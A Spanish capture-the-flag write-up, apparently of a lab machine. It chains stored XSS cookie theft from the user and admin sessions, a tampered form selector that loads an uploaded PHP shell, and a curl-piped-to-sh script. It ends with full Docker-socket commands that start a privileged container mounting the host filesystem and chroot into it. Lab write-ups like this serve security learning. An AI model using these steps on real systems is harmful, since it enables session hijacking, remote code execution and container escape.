
---------------------
#xss #docker #contenedor #container #coockie #cookiehijacking


----------------

![[Pasted image 20260731162005.png]]

###### Lo que nos encontramos de primeras es 
![[Pasted image 20260211183807.png]]
![[Pasted image 20260211183817.png]]
![[Pasted image 20260211183828.png]]
###### Dejamos hydra de fondo aunque no confio mucho asi que vamos a probar con el apartado **contact us** buscando **xss**
![[Pasted image 20260211184225.png]]![[Pasted image 20260211184250.png]]
###### Y conseguimos nuestra cookie, vamos a logearnos con la cookie y avanzamos consiguiendo la primera flag, vamos a investigar las nuevas funcionalidades
![[Pasted image 20260211184353.png]]
###### Disponemos de un chat para hablar con el administrador, por lo que podriamos volver a intentar robar la cookie de sesion


![[Pasted image 20260211184448.png]]
###### Aunque esta vez, si esta bien sanitizado por lo que vamos a tener que inventarnos algo nuevo
![[Pasted image 20260211192652.png]]
###### Aqui lo que he hecho despues de quedarme sin ideas ha sido enviar la url del apartado **view feedback** que es el apartado que hemos infectado con nuestro **xss**, sorprendentemente funciono y me devolvio la cookie del admin. **El primer mensaje esta mal, me equivoque de extension**. A continuacion muestro la seccion **view feeback** y cookie obtenida 
![[Pasted image 20260211192842.png]]
###### La de arriba es la del usuario **mod** que ya somos y estamos logeados
![[Pasted image 20260211192907.png]]
###### Aqui es donde se guardan los mensajes que habiamos enviado previamente en el apartado **contact us**. Ahora vamos a logearnos como **admin**
![[Pasted image 20260211193006.png]]
###### Lo unico de interes en el panel del admin es lo siguiente
![[Pasted image 20260211193044.png]]
###### Aunque en el selector no aparece **finance** que si recordamos en el archivo de texto que nos daba una contrasena se le hacia mencion 
![[Pasted image 20260211193124.png]]
###### Lo que despues de leer he probado es desde el codigo fuente cambiar la direccion a la que hace el submit el selector que podemos ver 
![[Pasted image 20260211193243.png]]
###### Vamos a cambiar el valor del selector dandole **finance.php** ya que en el mensaje decia que se podia ver de forma interna
![[Pasted image 20260211193330.png]]
###### Explico la forma de hacerlo porque al principio no me ha funcionado, fallo mio por las prisas. Las dos posiciones del selector son 
![[Pasted image 20260211193500.png]]
![[Pasted image 20260211193508.png]]
###### Nosotros volvemos a la forma base donde no vemos nada, editamos el valor del selector y ahi seleccionamos lottery, para que de esta forma al intentar cargar lo que deberia ser lottery nos cargara lo que nosotros queremos que es finance.
![[Pasted image 20260211193620.png]]
###### Introducimos la contrasena que encontramos en el archivo de texto
![[Pasted image 20260211193658.png]]
![[Pasted image 20260211193716.png]]
![[Pasted image 20260211193758.png]]
###### Peeeeero cuando voy a la carpeta uploads veo lo siguiente 
![[Pasted image 20260211193847.png]]
###### Tiene sentio que no este en esta carpeta ya que la hemos manipulado es **finance** que esta en otro sistema y no podemos llegar a el. Por lo que despues de un rato, intente cambiar el valor que previamente habiamos modificado para poder ver la pagina finance a **/uploads/shell.php** que es donde deberia estar nuestra shell y funciono
![[Pasted image 20260211195005.png]]
![[Pasted image 20260211195041.png]]
###### Peeeero estamos en un contenedor, asi que vamos a intentar escapar o montarnos el sistema host en nuestro contenedor, para empezar a escanear he encontrado un script bastante interesante pero que no nos da muchos resultados. Como esta muy capado el contenedor y unicamente tenemos **curl** hacemos una peticion y la ejecutamos con **sh** 
![[Pasted image 20260211200443.png]]
![[Pasted image 20260211200430.png]]
###### Despues de un rato largo y mucha lectura, encontre un write up parecio a nuestro problema en el que montaba el sistema host en un contenedor para acceder a el y ver todo el contenido, esta parte me ha costado muchisimo, gracias a que encontre el write up, los comandos usados son 
```
# Get the available images  

curl --unix-socket /var/run/docker.sock http://localhost/images/json
```
###### Esto nos va a devolver informacion de los conteneores disponibles.
![[Pasted image 20260211205428.png]]
```
# Create new container, use php:8.1-cli as it is an existing image  

curl -X POST --unix-socket /var/run/docker.sock -H "Content-Type: application/json" -d '{  
  "Image": "php:8.1-cli",  
  "Cmd": ["/bin/sh"],  
  "Tty": true,  
  "HostConfig": {  
    "Privileged": true,  
    "Binds": ["/:/host"]  
  }  
}' http://localhost/containers/create
```
###### Creamos el nuevo contenedor y nos queamos con el id que nos va a devolver para mas adelante 
![[Pasted image 20260211205601.png]]
```
# Create the new container with the previous id  

curl -X POST --unix-socket /var/run/docker.sock http://localhost/containers/1eb09c200c4997d44902548fa8cd2ce500083fcbda33ee330f46c0ae8e997b4d/start
```

```
# Access the host filesystem  

docker exec -it 1eb09c200c4997d44902548fa8cd2ce500083fcbda33ee330f46c0ae8e997b4d chroot /host /bin/bash
```
###### Y ahora, cuando accedemos al directorio root podemos ver la flag lo que quiere decir que todos los pasos anteriores han fucionado correctamente
![[Pasted image 20260211205752.png]]
